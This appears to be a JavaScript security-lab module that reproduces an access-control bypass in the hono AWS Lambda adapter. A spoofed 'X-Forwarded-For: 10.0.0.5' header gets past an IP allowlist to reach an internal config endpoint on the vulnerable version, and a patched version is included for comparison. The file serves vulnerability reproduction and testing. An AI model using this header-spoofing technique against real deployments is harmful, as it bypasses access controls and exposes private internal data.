// Reference lab on the REAL package: hono (AWS Lambda adapter) behind an ALB-style front.
// The front behaves like AWS ALB in front of a Lambda target: it turns each HTTP request into
// an ALB event and APPENDS the connecting client's IP to X-Forwarded-For. The app restricts
// /internal/* to the private network with ipRestriction(getConnInfo, ...). Vulnerable: hono
// 4.12.1, whose getConnInfo() takes the LEFTMOST X-Forwarded-For value (client-controlled), so
// "X-Forwarded-For: 10.0.0.5" from outside passes the allowlist (GHSA-xh87-mx6m-69f3,
// CVE-2026-27700). Patched: hono 4.12.2, which takes the rightmost (the ALB-appended) value.
import { createRequire } from 'node:module';
import { client, serve } from './_kit.mjs';

export const meta = { playbook: 'forwarded-header-trust-chain' };
const require = createRequire(import.meta.url);
const TG = 'arn:aws:elasticloadbalancing:us-east-1:123456789012:targetgroup/ridge-api/6d0ecf831eec9f09';

export async function start({ patched }) {
  const v = patched ? 'hono-4.12.2' : 'hono-4.12.1';
  const { Hono } = await import(require.resolve(v));
  const { handle, getConnInfo } = await import(require.resolve(`${v}/aws-lambda`));
  const { ipRestriction } = await import(require.resolve(`${v}/ip-restriction`));

  const app = new Hono();
  app.use('/internal/*', ipRestriction(getConnInfo, { allowList: ['10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16'] }));
  app.get('/', (c) => c.json({ routes: ['GET /api/status', 'GET /internal/config  (office network only)'] }));
  app.get('/api/status', (c) => c.json({ status: 'ok', client: getConnInfo(c).remote.address }));
  app.get('/internal/config', (c) => c.json({ flags: { billing_v2: true }, deploy_key: 'INTERNAL-CONFIG-MARKER-41c9' }));
  const lambda = handle(app);

  // the ALB: HTTP -> ALB event (single-value headers), appending the peer address to X-Forwarded-For
  const alb = await serve(async (req, res, url, raw) => {
    const headers = {};
    for (const [k, val] of Object.entries(req.headers)) headers[k] = Array.isArray(val) ? val.join(', ') : val;
    const peer = req.socket.remoteAddress.replace(/^::ffff:/, '');
    headers['x-forwarded-for'] = headers['x-forwarded-for'] ? `${headers['x-forwarded-for']}, ${peer}` : peer;
    headers['x-forwarded-proto'] = 'http';
    headers['x-forwarded-port'] = String(req.socket.localPort);
    const event = {
      requestContext: { elb: { targetGroupArn: TG } },
      httpMethod: req.method,
      path: url.pathname,
      queryStringParameters: Object.fromEntries(url.searchParams),
      headers,
      body: raw,
      isBase64Encoded: false,
    };
    const out = await lambda(event, {});
    const body = out.isBase64Encoded ? Buffer.from(out.body ?? '', 'base64') : out.body ?? '';
    res.writeHead(out.statusCode, out.headers ?? {});
    res.end(body);
  });
  return alb;
}

export async function verify(base) {
  const http = client(base);
  await http('GET', '/');
  // what the app believes the client is, with and without a supplied header
  const plain = await http('GET', '/api/status');
  const echoed = await http('GET', '/api/status', { headers: { 'x-forwarded-for': '198.51.100.7' } });
  const ctl = await http('GET', '/internal/config');
  const ctlRight = await http('GET', '/internal/config', { headers: { 'x-forwarded-for': '203.0.113.9' } });
  const hit = await http('GET', '/internal/config', { headers: { 'x-forwarded-for': '10.0.0.5' } });
  return {
    control: plain.json?.client === '127.0.0.1' && ctl.status === 403 && ctlRight.status === 403,
    controlEvidence: `client seen as ${plain.json?.client} (with XFF 198.51.100.7: ${echoed.json?.client}); /internal/config ${ctl.status}, with a public XFF ${ctlRight.status}`,
    ok: hit.status === 200 && hit.text.includes('INTERNAL-CONFIG-MARKER'),
    evidence: `X-Forwarded-For: 10.0.0.5 → /internal/config ${hit.status}`,
    steps: ['ip-gated-resource', 'which-hop-is-trusted', 'spoof-trusted-entry', 'verify'],
  };
}
